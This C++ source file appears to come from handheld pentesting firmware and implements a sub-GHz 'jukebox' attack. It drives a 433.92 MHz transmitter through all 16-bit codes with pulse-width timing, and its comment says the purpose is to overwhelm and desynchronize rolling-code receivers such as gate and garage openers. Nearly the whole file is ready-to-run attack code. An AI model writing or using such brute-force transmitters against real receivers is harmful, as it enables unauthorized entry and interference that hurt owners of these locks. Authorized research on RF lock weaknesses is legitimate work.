#include "rf_jukebox.h"
#include "rf_utils.h"
#include "core/display.h"
#include <globals.h>

static float jb_freq = 433.92;

// Jukebox attack — rapidly cycles through code blocks
// to overwhelm and desynchronize rolling-code receivers
void rf_jukebox() {
    while (true) {
        options = {
            {"Start", []() { returnToMenu = false; }},
            {"Frequency: " + String(jb_freq, 2) + " MHz", []() {}},
            {"Back", []() { returnToMenu = true; }},
        };
        loopOptions(options);

        if (returnToMenu) return;

        int txpin;
        if (bruceConfigPins.rfModule == CC1101_SPI_MODULE) {
            txpin = bruceConfigPins.CC1101_bus.io0;
            if (!initRfModule("tx", jb_freq)) return;
        } else {
            txpin = bruceConfigPins.rfTx;
            if (!initRfModule("tx")) return;
        }

        pinMode(txpin, OUTPUT);
        setMHZ(jb_freq);

        // Rapidly cycle through 16-bit code space
        for (uint16_t code = 0; code < 0xFFFF && !check(EscPress); code++) {
            // Send each code twice with short gap
            for (int rep = 0; rep < 2 && !check(EscPress); rep++) {
                digitalWrite(txpin, HIGH); delayMicroseconds(400);
                digitalWrite(txpin, LOW);  delayMicroseconds(400);

                for (int bit = 15; bit >= 0; bit--) {
                    bool b = (code >> bit) & 1;
                    digitalWrite(txpin, HIGH);
                    delayMicroseconds(b ? 800 : 400);
                    digitalWrite(txpin, LOW);
                    delayMicroseconds(b ? 400 : 800);
                }

                digitalWrite(txpin, HIGH); delayMicroseconds(400);
                digitalWrite(txpin, LOW);  delayMicroseconds(800);
            }

            if (code % 256 == 0) {
                displayRedStripe(
                    String("Jukebox ") + String(code) + "/65535",
                    getComplementaryColor2(bruceConfig.priColor),
                    bruceConfig.priColor
                );
            }
        }

        digitalWrite(txpin, LOW);
        deinitRfModule();
    }
}